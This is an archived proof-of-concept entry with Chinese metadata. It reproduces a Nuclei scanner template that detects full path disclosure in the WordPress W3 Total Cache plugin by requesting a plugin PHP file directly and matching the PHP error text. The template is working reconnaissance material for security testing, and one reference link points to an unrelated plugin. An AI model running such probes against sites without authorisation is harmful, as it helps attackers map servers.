---
title: 'wp-w3-total-cache-fpd: WordPress W3 Total Cache - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: boldgrid
product: WordPress W3 Total Cache
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-w3-total-cache-fpd.yaml
biupoc_url: https://poc.biu.life/ti/wPJ9DWADl4C-Xzgq7Mc2FCVMO7rf9kd_3KF9gm6LwEjI0iqR6TI_mQ4YwRsoitSrL5ZAltN44_jw9CG5hqTKeVvZN1mInVCyVt4o7dvWq25T7b3PBY4fDpc
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-w3-total-cache-full-path-disclosure_28565
- https://cve.imfht.com/poc_detail/0248340d1f36ff151e0867be277692740f2d52a9?lang=en
---

# wp-w3-total-cache-fpd: WordPress W3 Total Cache - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wPJ9DWADl4C-Xzgq7Mc2FCVMO7rf9kd_3KF9gm6LwEjI0iqR6TI_mQ4YwRsoitSrL5ZAltN44_jw9CG5hqTKeVvZN1mInVCyVt4o7dvWq25T7b3PBY4fDpc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress W3 Total Cache
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress W3 Total Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-w3-total-cache-fpd

info:
  name: WordPress W3 Total Cache - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress W3 Total Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/advanced-iframe/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/w3-total-cache"
  tags: wp,wordpress,wp-plugin,fpd,w3-total-cache,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/w3-total-cache/inc/lightbox/purchase.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
          - 'contains(body, "w3-total-cache")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 490a0046304402202eb6c1890da5adea739cee3925f069010a92eafcb97066eaa90967924489786e02205bf86e881422a2c88c7711bbe68fedd26f34ce13829da214d2d245118b621dc5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-w3-total-cache-fpd-wordpress-w3-total-cache-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-w3-total-cache-fpd-wordpress-w3-total-cache-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-w3-total-cache-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-w3-total-cache-full-path-disclosure_28565
- https://cve.imfht.com/poc_detail/0248340d1f36ff151e0867be277692740f2d52a9?lang=en
